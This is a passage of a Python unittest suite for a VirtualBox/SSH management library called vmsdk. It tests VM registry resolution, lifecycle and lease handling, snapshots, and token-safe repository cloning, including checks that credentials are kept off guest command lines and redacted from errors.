#!/usr/bin/env python3
"""Hermetic + live tests for vmsdk (stdlib unittest; run: python scripts/lib/test-vmsdk.py).

Hermetic tests mock `vbox` and the SSH client, so they run on any box. The
`TestLiveUbuntu` class is guarded by a reachability probe and is skipped (not
failed) when ubuntu_new is not up on 127.0.0.1:2222.
"""
import contextlib
import hashlib
import importlib.util
import io
import json
import os
import re
import shlex
import shutil
import socket
import subprocess
import sys
import threading
import time
import unittest
from pathlib import Path
from unittest import mock

if (__name__ == "__main__" and importlib.util.find_spec("paramiko") is None and shutil.which("uv")
        and "VMSDK_TEST_UNDER_UV" not in os.environ):
    os.environ["VMSDK_TEST_UNDER_UV"] = "1"
    sys.exit(subprocess.call(
        ["uv", "run", "--no-project", "--python", sys.executable,
         "--with", "paramiko>=3.4,<6", "--with", "python-dotenv>=1.0,<2",
         "python", __file__, *sys.argv[1:]]))

sys.path.insert(0, str(Path(__file__).resolve().parent))
import vmsdk

_REAL_LEASE = getattr(vmsdk.VM, "_lease", None)
if _REAL_LEASE is not None:
    vmsdk.VM._lease = lambda self, verb: None
_LEASE_SH = str(Path(vmsdk.__file__).resolve().parent.parent / "vm" / "vm-lease.sh")

import atexit
import tempfile

_KSTUB_DIR = tempfile.mkdtemp(prefix="test-vmsdk-kstub.")
atexit.register(shutil.rmtree, _KSTUB_DIR, ignore_errors=True)
_KSTUB_SECRET_TOOL = r'''#!/usr/bin/env bash
printf 'secret-tool %s\n' "$*" >>"$KSTUB_LOG"
verb="$1"; shift
[ "${1:-}" = --all ] && shift
if [ "$verb" = store ]; then shift 2; fi
q=""
while [ "$#" -ge 2 ]; do q="$q $1=$2"; shift 2; done
case "$verb" in
    store) IFS= read -r val || true; printf '%s\t%s\n' "${q# }" "$val" >>"$KSTUB_STORE"; exit 0 ;;
esac
rc=1
while IFS="$(printf '\t')" read -r attrs val; do
    m=1
    for p in $q; do case " $attrs " in *" $p "*) ;; *) m=0 ;; esac; done
    [ "$m" = 1 ] || continue
    case "$verb" in
        lookup) printf '%s' "$val"; exit 0 ;;
        search) printf '[/stub]\nlabel = stub\nsecret = %s\n' "$val"; rc=0 ;;
    esac
done <"$KSTUB_STORE"
[ "$verb" = search ] && exit 0
exit "$rc"
'''
_KSTUB_BUSCTL = r'''#!/usr/bin/env bash
printf 'busctl %s\n' "$*" >>"$KSTUB_LOG"
case "$*" in *" Locked") echo "b false" ;; esac
'''
for _n, _body in (("secret-tool", _KSTUB_SECRET_TOOL), ("busctl", _KSTUB_BUSCTL)):
    _p = Path(_KSTUB_DIR) / _n
    _p.write_text(_body)
    _p.chmod(0o755)
_KSTUB_STORE = str(Path(_KSTUB_DIR) / "keyring.tsv")
_KSTUB_LOG = str(Path(_KSTUB_DIR) / "keyring.log")
Path(_KSTUB_STORE).write_text("")
Path(_KSTUB_LOG).write_text("")
os.environ.update({"PATH": _KSTUB_DIR + os.pathsep + os.environ["PATH"],
                   "KSTUB_STORE": _KSTUB_STORE, "KSTUB_LOG": _KSTUB_LOG,
                   "DBUS_SESSION_BUS_ADDRESS": "unix:path=" + _KSTUB_DIR + "/stub-bus"})
os.environ.pop("CREDENTIALS_DIRECTORY", None)
os.environ.pop("HIMMEL_SECRETS_KEYRING", None)
for _n in ("secret-tool", "busctl"):
    if not (shutil.which(_n) or "").startswith(_KSTUB_DIR):
        sys.exit(f"test-vmsdk: {_n} does not resolve to the stub keyring; aborting")


_LT_FIXTURES = Path(__file__).resolve().parent.parent / "jira" / "src" / "fixtures"
_LTV_STUB = Path(_KSTUB_DIR) / "live-test-stub.js"
_LTV_STUB.write_text(
    "const fs = require('fs');\n"
    "if (process.env.LTV_LOG) fs.appendFileSync(process.env.LTV_LOG, process.argv.slice(2).join(' ') + '\\n');\n"
    "if (process.env.LTV_RC) process.exit(Number(process.env.LTV_RC));\n"
    f"process.stdout.write(fs.readFileSync(process.env.LTV_FILE || {json.dumps(str(_LT_FIXTURES / 'live-test-ok.json'))}, 'utf8'));\n")
_LT_MARKED = Path(_KSTUB_DIR) / "live-test-marked.json"
_LT_MARKED.write_text(json.dumps({"context": True, "own_keys": ["ACME-9577"], "test_project": "HTEST", "problem": None, "jira_configured": True}))
os.environ["HIMMEL_VMSDK_JIRA_CLI"] = str(_LTV_STUB)
os.environ.pop("HIMMEL_JIRA_LIVE_TEST", None)


def _kreset():
    Path(_KSTUB_STORE).write_text("")
    Path(_KSTUB_LOG).write_text("")


def _kput(name, value):
    with open(_KSTUB_STORE, "a") as fh:
        fh.write(f"service=himmel key={name} scope=user\t{value}\n")


class _FakeChannel:
    def __init__(self, rc, data=b""):
        self._rc, self._chunks = rc, [data]
    def recv(self, size):
        return self._chunks.pop(0) if self._chunks else b""
    def recv_exit_status(self):
        return self._rc


class _FakeStream:
    def __init__(self, data, rc=0):
        self._data = data.encode()
        self.channel = _FakeChannel(rc, self._data)
    def read(self):
        return self._data


class _FakeClient:
    """Stand-in for paramiko.SSHClient covering exec_command + close."""
    def __init__(self, rc=0, out="", err=""):
        self._rc, self._out, self._err = rc, out, err
        self.closed = False
    def exec_command(self, cmd, get_pty=False, timeout=None):
        return (None, _FakeStream(self._out, self._rc), _FakeStream(self._err))
    def close(self):
        self.closed = True


def _windows_guest_registry():
    reg = json.loads(vmsdk._REGISTRY.read_text())
    reg["winguest"] = {"os": "windows", "ssh_port": 2223,
                       "user_env": "windows_vm_user", "pass_env": "windows_vm_pass"}
    return mock.patch.object(vmsdk, "_load_registry", return_value=reg)


class TestConstruction(unittest.TestCase):
    def _env(self, **kw):
        base = {"ubuntu_vm_user": "osboxes", "ubuntu_vm_pass": "pw"}
        base.update(kw)
        return base

    def test_known_vm_resolves_fields(self):
        with mock.patch.dict(os.environ, self._env(), clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                vm = vmsdk.VM("ubuntu_new")
        self.assertEqual(vm.os, "ubuntu")
        self.assertEqual(vm.port, 2222)
        self.assertEqual(vm.host, "127.0.0.1")
        self.assertEqual(vm.user, "himmel")
        self.assertEqual(vm.password, "pw")

    def test_literal_user_wins_over_stale_env_var(self):
        """A registry entry's literal 'user' must win over
        'user_env', even when the env var it names is set to something else
        entirely — this is the exact failure mode that shipped silently
        (ubuntu_new's real guest user is 'himmel'; .env's ubuntu_vm_user was
        stale at the retired VM's 'osboxes', and vmsdk failed BOTH password
        and key auth because it connected as the wrong user for both
        attempts, not because the lane was down). Uses a throwaway registry
        + a POISONED env var so this is provable without touching the real
        scripts/lib/vms.json or scripts/lib/.env."""
        import tempfile
        tmp = tempfile.mkdtemp()
        self.addCleanup(lambda: shutil.rmtree(tmp, ignore_errors=True))
        reg_path = Path(tmp) / "vms.json"
        reg_path.write_text(json.dumps({
            "poisoned": {
                "os": "ubuntu", "ssh_port": 2299,
                "user": "himmel",
                "user_env": "ubuntu_vm_user", "pass_env": "ubuntu_vm_pass",
            }
        }))
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "osboxes", "ubuntu_vm_pass": "pw"},
                             clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                vm = vmsdk.VM("poisoned", registry_path=str(reg_path))
        self.assertEqual(vm.user, "himmel")

    def test_no_literal_user_falls_back_to_user_env(self):
        """Back-compat: an entry with no literal 'user' key still resolves
        from user_env exactly as before this fix."""
        import tempfile
        tmp = tempfile.mkdtemp()
        self.addCleanup(lambda: shutil.rmtree(tmp, ignore_errors=True))
        reg_path = Path(tmp) / "vms.json"
        reg_path.write_text(json.dumps({
            "nouser": {
                "os": "ubuntu", "ssh_port": 2298,
                "user_env": "ubuntu_vm_user", "pass_env": "ubuntu_vm_pass",
            }
        }))
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "osboxes", "ubuntu_vm_pass": "pw"},
                             clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                vm = vmsdk.VM("nouser", registry_path=str(reg_path))
        self.assertEqual(vm.user, "osboxes")

    def test_unknown_vm_lists_known(self):
        with self.assertRaises(vmsdk.VMError) as cm:
            vmsdk.VM("nope")
        self.assertIn("ubuntu_new", str(cm.exception))

    def test_missing_env_names_key(self):
        with mock.patch.dict(os.environ, {}, clear=True):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                with self.assertRaises(vmsdk.VMError) as cm:
                    vmsdk.VM("ubuntu_new")
        self.assertIn("ubuntu_vm_pass", str(cm.exception))

    def _config_vm(self, name, registry):
        tmp = tempfile.mkdtemp()
        self.addCleanup(lambda: shutil.rmtree(tmp, ignore_errors=True))
        cfg = Path(tmp) / "config.json"
        cfg.write_text(json.dumps({"vm": {"registry": registry}}))
        env = {"HIMMEL_VM_MODE_CONFIG": str(cfg), "ubuntu_vm_user": "osboxes",
               "ubuntu_vm_pass": "pw", "other_pass": "pw2"}
        with mock.patch.dict(os.environ, env, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                return vmsdk.VM(name)

    def test_config_registry_entry_with_only_validated_fields_constructs(self):
        vm = self._config_vm("extra", {"extra": {"os": "ubuntu", "ssh_port": 2240}})
        self.assertEqual((vm.port, vm.user, vm.password), (2240, "himmel", "pw"))

    def test_config_registry_override_of_shipped_entry_keeps_its_credentials(self):
        vm = self._config_vm("ubuntu_new", {"ubuntu_new": {"os": "ubuntu", "ssh_port": 2250}})
        self.assertEqual((vm.port, vm.user, vm.password), (2250, "himmel", "pw"))

    def test_config_registry_own_user_env_is_not_shadowed_by_inherited_user(self):
        vm = self._config_vm("extra", {"extra": {"os": "ubuntu", "ssh_port": 2240,
                                                 "user_env": "ubuntu_vm_user", "pass_env": "other_pass"}})
        self.assertEqual((vm.user, vm.password), ("osboxes", "pw2"))

    def test_vm_entry_back_compat_unchanged(self):
        import tempfile
        tmp = tempfile.mkdtemp()
        self.addCleanup(lambda: shutil.rmtree(tmp, ignore_errors=True))
        reg_path = Path(tmp) / "vms.json"
        reg_path.write_text(json.dumps({
            "plainvm": {"os": "ubuntu", "ssh_port": 2222,
                        "user_env": "ubuntu_vm_user", "pass_env": "ubuntu_vm_pass"},
        }))
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "osboxes", "ubuntu_vm_pass": "pw"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                vm = vmsdk.VM("plainvm", registry_path=str(reg_path))
        self.assertEqual(vm.host, "127.0.0.1")
        self.assertEqual(vm.port, 2222)
        self.assertEqual(vm.user, "osboxes")
        self.assertEqual(vm.password, "pw")


class TestLifecycleExec(unittest.TestCase):
    def _vm(self):
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "osboxes", "ubuntu_vm_pass": "pw"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                return vmsdk.VM("ubuntu_new")

    def test_up_waits_for_ssh(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.vbox, "ensure_running") as er, \
             mock.patch.object(vmsdk, "_running_vms", return_value=["ubuntu_new"]), \
             mock.patch.object(vmsdk.vbox, "wait_for_ssh", return_value="SSH-2.0-x") as w:
            self.assertEqual(vm.up(), "SSH-2.0-x")
            er.assert_called_once_with("ubuntu_new")
            w.assert_called_once_with("127.0.0.1", 2222)

    def test_run_non_sudo_merges_streams(self):
        vm = self._vm()
        fake = _FakeClient(rc=0, out="hi\n", err="")
        with mock.patch.object(vm, "ssh", return_value=fake):
            rc, out = vm.run("echo hi")
        self.assertEqual(rc, 0)
        self.assertIn("hi", out)

    def test_run_sudo_on_windows_raises(self):
        with mock.patch.dict(os.environ,
                             {"windows_vm_user": "demo", "windows_vm_pass": "pw"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                with _windows_guest_registry():
                    vm = vmsdk.VM("winguest")
        with self.assertRaises(vmsdk.VMError):
            vm.run("whoami", sudo=True)

    def test_down_invalidates_client(self):
        vm = self._vm()
        vm._client = mock.Mock()
        with mock.patch.object(vmsdk.vbox, "power_off"), \
             mock.patch.object(vmsdk, "_running_vms", return_value=[]):
            vm.down()
        self.assertIsNone(vm._client)

    def test_ensure_up_skips_when_reachable(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.socket, "create_connection"), \
             mock.patch.object(vm, "up") as u:
            self.assertIsNone(vm.ensure_up())
            u.assert_not_called()

    def test_ensure_up_calls_up_when_unreachable(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.socket, "create_connection", side_effect=OSError), \
             mock.patch.object(vm, "up", return_value="SSH-2.0-x") as u:
            self.assertEqual(vm.ensure_up(), "SSH-2.0-x")
            u.assert_called_once_with()

    def test_ssh_falls_back_to_key_on_auth_failure(self):
        import paramiko
        vm = self._vm()
        calls = []

        class _FakeSSH:
            def set_missing_host_key_policy(self, policy):
                pass
            def connect(self, **kw):
                calls.append(kw)
                if "password" in kw:
                    raise paramiko.AuthenticationException("password rejected")
            def close(self):
                pass

        with mock.patch.object(paramiko, "SSHClient", return_value=_FakeSSH()):
            client = vm.ssh()
        self.assertIsInstance(client, _FakeSSH)
        self.assertEqual(len(calls), 2)
        self.assertIn("password", calls[0])
        self.assertIn("key_filename", calls[1])

    def test_run_sudo_wraps_with_pty_and_password(self):
        vm = self._vm()
        rec = {}

        class _FakeC:
            def exec_command(self, cmd, get_pty=False, timeout=None):
                rec["cmd"], rec["pty"] = cmd, get_pty
                return (None, _FakeStream("done", 0), _FakeStream(""))

        with mock.patch.object(vm, "ssh", return_value=_FakeC()):
            rc, out = vm.run("apt-get update", sudo=True)
        self.assertEqual(rc, 0)
        self.assertTrue(rec["pty"])
        self.assertIn("sudo -S", rec["cmd"])
        self.assertIn("pw", rec["cmd"])


class TestVmLease(unittest.TestCase):
    def setUp(self):
        import tempfile
        home = tempfile.mkdtemp()
        self.addCleanup(lambda: shutil.rmtree(home, ignore_errors=True))
        for p in (mock.patch.dict(os.environ, {"ubuntu_vm_user": "osboxes", "ubuntu_vm_pass": "pw", "HOME": home}, clear=False),
                  mock.patch.object(vmsdk, "_load_dotenv_into_env"),
                  mock.patch.object(vmsdk, "_LEASE_TAKEN", set(), create=True),
                  mock.patch.object(vmsdk.subprocess, "run", side_effect=self._run)):
            p.start()
            self.addCleanup(p.stop)
        if _REAL_LEASE is not None:
            p = mock.patch.object(vmsdk.VM, "_lease", _REAL_LEASE)
            p.start()
            self.addCleanup(p.stop)
        self.events, self.timeouts = [], []
        self.fail_with = None

    def _run(self, argv, **kw):
        if list(argv[:2]) == ["bash", _LEASE_SH]:
            self.events.append(f"{argv[2]} {argv[3]}")
            self.timeouts.append(kw.get("timeout"))
            if isinstance(self.fail_with, BaseException):
                raise self.fail_with
            rc = self.fail_with if isinstance(self.fail_with, int) else 0
            return vmsdk.subprocess.CompletedProcess(argv, rc, "", "vm-lease: cannot write\n" if rc else "")
        return vmsdk.subprocess.CompletedProcess(argv, 0, "", "")

    def _vm(self, name="ubuntu_new"):
        return vmsdk.VM(name)

    def _readback(self, names):
        def rb():
            self.events.append("readback")
            return names
        return mock.patch.object(vmsdk, "_running_vms", side_effect=rb)

    def _up(self, vm):
        with mock.patch.object(vmsdk.vbox, "ensure_running"), \
             mock.patch.object(vmsdk.vbox, "wait_for_ssh", return_value="SSH-2.0-x"), \
             self._readback([vm.name]):
            return vm.up()

    def _down(self, vm):
        with mock.patch.object(vmsdk.vbox, "power_off"), self._readback([]):
            return vm.down()

    def _fake_ssh(self):
        import paramiko

        class _FakeSSH:
            def set_missing_host_key_policy(self, policy):
                pass
            def connect(self, **kw):
                pass
            def close(self):
                pass
        return mock.patch.object(paramiko, "SSHClient", side_effect=lambda: _FakeSSH())

    def test_up_takes_after_the_readback_bounded_at_15s(self):
        self.assertEqual(self._up(self._vm()), "SSH-2.0-x")
        self.assertEqual(self.events, ["readback", "take ubuntu_new"])
        self.assertEqual(self.timeouts, [15])

    def test_ensure_up_takes_only_when_it_boots(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.socket, "create_connection"):
            vm.ensure_up()
        self.assertEqual(self.events, [])
        with mock.patch.object(vmsdk.socket, "create_connection", side_effect=OSError), \
             mock.patch.object(vmsdk.vbox, "ensure_running"), \
             mock.patch.object(vmsdk.vbox, "wait_for_ssh", return_value="SSH-2.0-x"), \
             self._readback(["ubuntu_new"]):
            vm.ensure_up()
        self.assertEqual(self.events, ["readback", "take ubuntu_new"])

    def test_first_ssh_per_process_takes_once(self):
        vm = self._vm()
        with self._fake_ssh():
            vm.ssh()
            vm._invalidate()
            vm.ssh()
            self._vm().ssh()
        self.assertEqual(self.events, ["take ubuntu_new"])

    def test_down_drops_after_the_readback(self):
        self._down(self._vm())
        self.assertEqual(self.events, ["readback", "drop ubuntu_new"])

    def test_restore_takes_nothing(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.vbox, "restore_snapshot"), \
             mock.patch.object(vmsdk.vbox, "_run", return_value=(0, _SHOWVMINFO_SNAP)):
            vm.restore("suite-ready-v4")
        self.assertEqual(self.events, [])

    def test_a_failing_call_still_lets_each_verb_return(self):
        for kind in (1, vmsdk.subprocess.TimeoutExpired(["bash"], 15), FileNotFoundError("bash")):
            with self.subTest(kind=type(kind).__name__):
                self.events, self.fail_with = [], kind
                vmsdk._LEASE_TAKEN.clear()
                vm = self._vm()
                err = io.StringIO()
                with contextlib.redirect_stderr(err):
                    self.assertEqual(self._up(vm), "SSH-2.0-x")
                    self.assertIsNone(self._down(vm))
                    with self._fake_ssh():
                        self.assertIsNotNone(vm.ssh())
                self.assertEqual(self.events, ["readback", "take ubuntu_new", "readback", "drop ubuntu_new", "take ubuntu_new"])
                lines = err.getvalue().splitlines()
                self.assertEqual(len(lines), 3, lines)
                self.assertTrue(all(l.startswith("vm-lease: ") for l in lines), lines)


class TestLeaseScopePin(unittest.TestCase):
    SHOWVMINFO = 'name="{n}"\nForwarding(0)="ssh,tcp,127.0.0.1,2233,,22"\n'

    def test_scope_and_port_match_the_constructor(self):
        import tempfile
        tmp = tempfile.mkdtemp()
        self.addCleanup(lambda: shutil.rmtree(tmp, ignore_errors=True))
        stub = Path(tmp) / "VBoxManage"
        stub.write_text('#!/usr/bin/env bash\n[ "$1" = showvminfo ] || exit 1\n'
                        'printf \'name="%s"\\nForwarding(0)="ssh,tcp,127.0.0.1,2233,,22"\\n\' "$2"\n')
        stub.chmod(0o755)
        reg = json.loads((Path(vmsdk.__file__).resolve().parent / "vms.json").read_text())
        env = {k: "x" for spec in reg.values() for k in (spec.get("user_env"), spec.get("pass_env")) if k}
        env["HIMMEL_VM_AR_MAX"] = "2"
        env["HIMMEL_VM_BVL_MAX"] = "2"
        sub_env = dict(os.environ, HOME=tmp, VBOXMANAGE_PATH=str(stub), HIMMEL_VM_AR_MAX="2", HIMMEL_VM_BVL_MAX="2")
        for name in sorted(reg) + ["himmel-ar-1", "himmel-ar-3", "himmel-bvl-1", "himmel-bvl-3", "himmel-x"]:
            with self.subTest(name=name):
                with mock.patch.dict(os.environ, env, clear=False), \
                     mock.patch.object(vmsdk, "_load_dotenv_into_env"), \
                     mock.patch.object(vmsdk.vbox, "_info", return_value=self.SHOWVMINFO.format(n=name)):
                    try:
                        vm = vmsdk.VM(name)
                    except vmsdk.VMError:
                        vm = None
                builds = vm is not None
                scope = vmsdk.subprocess.run(["bash", _LEASE_SH, "scope", name], env=sub_env,
                                             capture_output=True, text=True, timeout=30).stdout.strip()
                self.assertEqual(scope == "save", builds, f"scope={scope!r}")
                if builds:
                    port = vmsdk.subprocess.run(["bash", _LEASE_SH, "port", name], env=sub_env,
                                                capture_output=True, text=True, timeout=30).stdout.strip()
                    self.assertEqual(port, str(vm.port))


class TestSnapshots(unittest.TestCase):
    def setUp(self):
        import tempfile
        home = tempfile.mkdtemp()
        self.addCleanup(lambda: shutil.rmtree(home, ignore_errors=True))
        env = mock.patch.dict(os.environ, {"HOME": home})
        env.start()
        self.addCleanup(env.stop)

    def _vm(self):
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "osboxes", "ubuntu_vm_pass": "pw"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                return vmsdk.VM("ubuntu_new")

    def test_restore_invalidates_client(self):
        vm = self._vm()
        vm._client = mock.Mock()
        with mock.patch.object(vmsdk.vbox, "restore_snapshot"), \
             mock.patch.object(vmsdk, "_current_snapshot", return_value="clean"):
            vm.restore("clean")
        self.assertIsNone(vm._client)

    def test_baseline_existing_snapshot_restores_no_provision(self):
        vm = self._vm()
        with mock.patch.object(vm, "snapshots", return_value=["clean"]), \
             mock.patch.object(vm, "restore") as r, \
             mock.patch.object(vm, "up") as u, \
             mock.patch.object(vm, "provision") as p, \
             mock.patch.object(vm, "snapshot") as s:
            result = vm.baseline("clean")
        self.assertEqual(result, "restored")
        r.assert_called_once_with("clean")
        u.assert_called_once_with()
        p.assert_not_called()
        s.assert_not_called()

    def test_baseline_absent_snapshot_provisions_once(self):
        vm = self._vm()
        with mock.patch.object(vm, "snapshots", return_value=[]), \
             mock.patch.object(vm, "up") as u, \
             mock.patch.object(vm, "provision") as p, \
             mock.patch.object(vm, "snapshot") as s:
            result = vm.baseline("clean")
        self.assertEqual(result, "provisioned")
        u.assert_called_once_with()
        p.assert_called_once_with()
        s.assert_called_once_with("clean")


class TestClone(unittest.TestCase):
    def setUp(self):
        envp = mock.patch.dict(os.environ,
            {"ubuntu_vm_user": "u", "ubuntu_vm_pass": "p",
             "windows_vm_user": "u", "windows_vm_pass": "p",
             "himmel_github_token_vm": "TKN"}, clear=False)
        envp.start(); self.addCleanup(envp.stop)
        dp = mock.patch.object(vmsdk, "_load_dotenv_into_env")
        dp.start(); self.addCleanup(dp.stop)
        self.pushed = []
        pp = mock.patch.object(
            vmsdk.VM, "push_file",
            new=lambda vm_self, local, remote, data=None, **kw: self.pushed.append((remote, data)) or remote)
        pp.start(); self.addCleanup(pp.stop)

    def _vm(self, name="ubuntu_new"):
        return vmsdk.VM(name)

    @staticmethod
    def _guest(cmd, **kw):
        """A fresh guest: dest absent, mktemp yields a private dir, the rest succeeds."""
        if cmd.startswith("test -e"):
            return (1, "")
        return (0, "/tmp/tok.X" if "mktemp" in cmd else "")

    def test_clone_uses_tokenless_url(self):
        vm = self._vm()
        calls = []
        def fake_run(cmd, **kw):
            calls.append(cmd)
            return self._guest(cmd)
        with mock.patch.object(vm, "run", side_effect=fake_run):
            dest = vm.clone_himmel(ref="main", depth=1)
        self.assertEqual(dest, "~/himmel")
        joined = "\n".join(calls)
        self.assertIn("https://github.com/yotamleo-org/Himmel.git", joined)  # leak-allow: hostname assertion on the credential-free clone URL
        self.assertNotIn("TKN", joined)
        self.assertIn("--depth 1", joined)
        self.assertIn("--branch main", joined)
        self.assertNotIn("set-url", joined)

    def test_clone_slug_is_current_repo(self):
        self.assertEqual(vmsdk.OWNER_REPO, "yotamleo-org/Himmel")  # leak-allow: hostname pins the repo slug after the 2026-10-19 move

    def _clone_failing(self, env, out):
        vm = self._vm()
        def fake_run(cmd, **kw):
            if " clone " in cmd:
                return (128, out)
            return self._guest(cmd)
        with mock.patch.dict(os.environ, env, clear=False), \
             mock.patch.object(vm, "run", side_effect=fake_run):
            for k in ("himmel_github_token_vm", "himmel_github_token_vm2"):
                if k not in env:
                    os.environ.pop(k, None)
            with self.assertRaises(vmsdk.VMError) as cm:
                vm.clone_himmel()
        return str(cm.exception)

    def test_clone_vm2_auth_failure_says_token_cannot_read_private_repo(self):
        msg = self._clone_failing({"himmel_github_token_vm2": "TKN2"},
                                  "remote: Repository not found.\nfatal: repository not found")
        self.assertIn("himmel_github_token_vm2", msg)
        self.assertIn("read-only", msg)

    def test_clone_vm_token_failure_has_no_vm2_hint(self):
        msg = self._clone_failing({"himmel_github_token_vm": "TKN"},
                                  "remote: Repository not found.")
        self.assertNotIn("read-only", msg)

    def _clone_joined(self, env):
        vm = self._vm()
        calls = []
        def fake_run(cmd, **kw):
            calls.append(cmd)
            return self._guest(cmd)
        with mock.patch.dict(os.environ, env, clear=False), \
             mock.patch.object(vm, "run", side_effect=fake_run):
            for k in ("himmel_github_token_vm", "himmel_github_token_vm2"):
                if k not in env:
                    os.environ.pop(k, None)
            vm.clone_himmel()
        return "\n".join(calls)

    def _pushed_tokens(self):
        return [d for r, d in self.pushed if r.endswith("/token")]

    def test_clone_token_only_vm2(self):
        self._clone_joined({"himmel_github_token_vm2": "TKN2"})
        self.assertEqual(self._pushed_tokens(), [b"TKN2"])

    def test_clone_token_vm_wins_over_vm2(self):
        joined = self._clone_joined({"himmel_github_token_vm": "TKN1",
                                     "himmel_github_token_vm2": "TKN2"})
        self.assertEqual(self._pushed_tokens(), [b"TKN1"])
        self.assertNotIn("TKN", joined)

    def test_clone_token_neither_names_both(self):
        with self.assertRaises(vmsdk.VMError) as cm:
            self._clone_joined({})
        self.assertIn("himmel_github_token_vm or", str(cm.exception))
        self.assertIn("himmel_github_token_vm2", str(cm.exception))

    def test_clone_loads_both_token_keys_from_dotenv(self):
        vm = self._vm()
        with mock.patch.object(vmsdk, "_load_dotenv_into_env") as ld, \
             mock.patch.object(vm, "run",
                               side_effect=lambda cmd, **kw: self._guest(cmd)):
            vm.clone_himmel()
        ld.assert_called_with(["himmel_github_token_vm", "himmel_github_token_vm2"])

    def test_clone_refuses_existing_dest(self):
        vm = self._vm()
        def fake_run(cmd, **kw):
            if "rev-parse" in cmd:
                return (128, "fatal: not a git repository")
            return (0, "")
        with mock.patch.object(vm, "run", side_effect=fake_run):
            with self.assertRaises(vmsdk.VMError) as cm:
                vm.clone_himmel()
        self.assertIn("not a git checkout", str(cm.exception))

    def test_clone_ref_cannot_start_with_a_dash(self):
        vm = self._vm()
        for ref in ("--force", "-x", "-"):
            with self.subTest(ref), mock.patch.object(vm, "run", return_value=(1, "")) as run:
                with self.assertRaises(vmsdk.VMError) as cm:
                    vm.clone_himmel(ref=ref)
                self.assertIn("invalid ref", str(cm.exception))
                run.assert_not_called()

    def test_clone_raises_on_clone_failure(self):
        vm = self._vm()
        def fake_run(cmd, **kw):
            if " clone " in cmd:
                return (128, "fatal: auth")
            return self._guest(cmd)
        with mock.patch.object(vm, "run", side_effect=fake_run):
            with self.assertRaises(vmsdk.VMError):
                vm.clone_himmel()

    def test_clone_windows_refuses_rather_than_put_the_token_on_a_command_line(self):
        with _windows_guest_registry():
            vm = self._vm("winguest")
        with mock.patch.object(vm, "run", return_value=(0, "")) as run:
            with self.assertRaises(vmsdk.VMError) as cm:
                vm.clone_himmel(ref="main", depth=1)
        self.assertIn("windows", str(cm.exception).lower())
        run.assert_not_called()


class TestCloneToken(unittest.TestCase):
    """The clone PAT never rides a guest command line (ps shows argv), the
    clone error carries no credential, and the two scripts that still named the
    pre-move slug clone from the current one."""

    def setUp(self):
        envp = mock.patch.dict(os.environ,
            {"ubuntu_vm_user": "u", "ubuntu_vm_pass": "p",
             "himmel_github_token_vm": "TKN"}, clear=False)
        envp.start(); self.addCleanup(envp.stop)
        dp = mock.patch.object(vmsdk, "_load_dotenv_into_env")
        dp.start(); self.addCleanup(dp.stop)

    def _clone(self, env=None, clone_out=None):
        """Run clone_himmel on a mocked guest; return (run commands, pushed
        blobs, error text or None)."""
        vm = vmsdk.VM("ubuntu_new")
        cmds, pushed = [], []
        def fake_run(cmd, **kw):
            cmds.append(cmd)
            if cmd.startswith("test -e"):
                return (1, "")
            if clone_out is not None and "clone" in cmd:
                return (128, clone_out)
            return (0, "/tmp/tok.X" if "mktemp" in cmd else "")
        def fake_push(local, remote, data=None, **kw):
            pushed.append((remote, data))
            return remote
        err = None
        with mock.patch.dict(os.environ, env or {}, clear=False), \
             mock.patch.object(vm, "run", side_effect=fake_run), \
             mock.patch.object(vm, "push_file", side_effect=fake_push):
            for k in ("himmel_github_token_vm", "himmel_github_token_vm2"):
                if env is not None and k not in env:
                    os.environ.pop(k, None)
            try:
                vm.clone_himmel()
            except vmsdk.VMError as e:
                err = str(e)
        return cmds, pushed, err

    def test_token_is_on_no_guest_command_line(self):
        cmds, pushed, _ = self._clone()
        self.assertTrue(cmds)
        for c in cmds:
            self.assertNotIn("TKN", c)
            self.assertNotIn("x-access-token", c)
        self.assertTrue(any(b"TKN" in (d or b"") for _, d in pushed),
                        "the token must reach the guest some other way")
        clone = next(c for c in cmds if " clone " in c)
        self.assertIn("GIT_ASKPASS=", clone)

    def test_askpass_dir_is_removed_even_when_the_clone_fails(self):
        cmds, _, err = self._clone(clone_out="fatal: nope")
        self.assertIsNotNone(err)
        self.assertTrue(any(c.startswith("rm -rf ") and "/tmp/tok.X" in c for c in cmds))

    def test_askpass_dir_is_removed_after_a_successful_clone(self):
        cmds, _, err = self._clone()
        self.assertIsNone(err)
        self.assertTrue(any(c.startswith("rm -rf ") and "/tmp/tok.X" in c for c in cmds))

    def test_failed_cleanup_is_reported_not_swallowed(self):
        vm = vmsdk.VM("ubuntu_new")
        def fake_run(cmd, **kw):
            if cmd.startswith("rm -rf "):
                return (1, "Permission denied")
            return (1, "") if cmd.startswith("test -e") else (0, "/tmp/tok.X" if "mktemp" in cmd else "")
        with mock.patch.object(vm, "run", side_effect=fake_run), \
             mock.patch.object(vm, "push_file", return_value="/x"):
            with self.assertRaises(vmsdk.VMError) as cm:
                vm.clone_himmel()
        self.assertIn("/tmp/tok.X", str(cm.exception))
        self.assertIn("token", str(cm.exception).lower())

    def test_clone_error_has_no_credential(self):
        _, _, err = self._clone(clone_out=(
            "fatal: unable to access 'https://x-access-token:TKN@github.com/o/r.git/': "
            "The requested URL returned error: 403 and https://bob:hunter2@example.com/x"))
        self.assertIsNotNone(err)
        self.assertNotIn("TKN", err)
        self.assertNotIn("hunter2", err)
        self.assertIn("403", err)

    def test_empty_primary_token_is_skipped_for_vm2(self):
        cmds, pushed, err = self._clone(env={"himmel_github_token_vm": "",
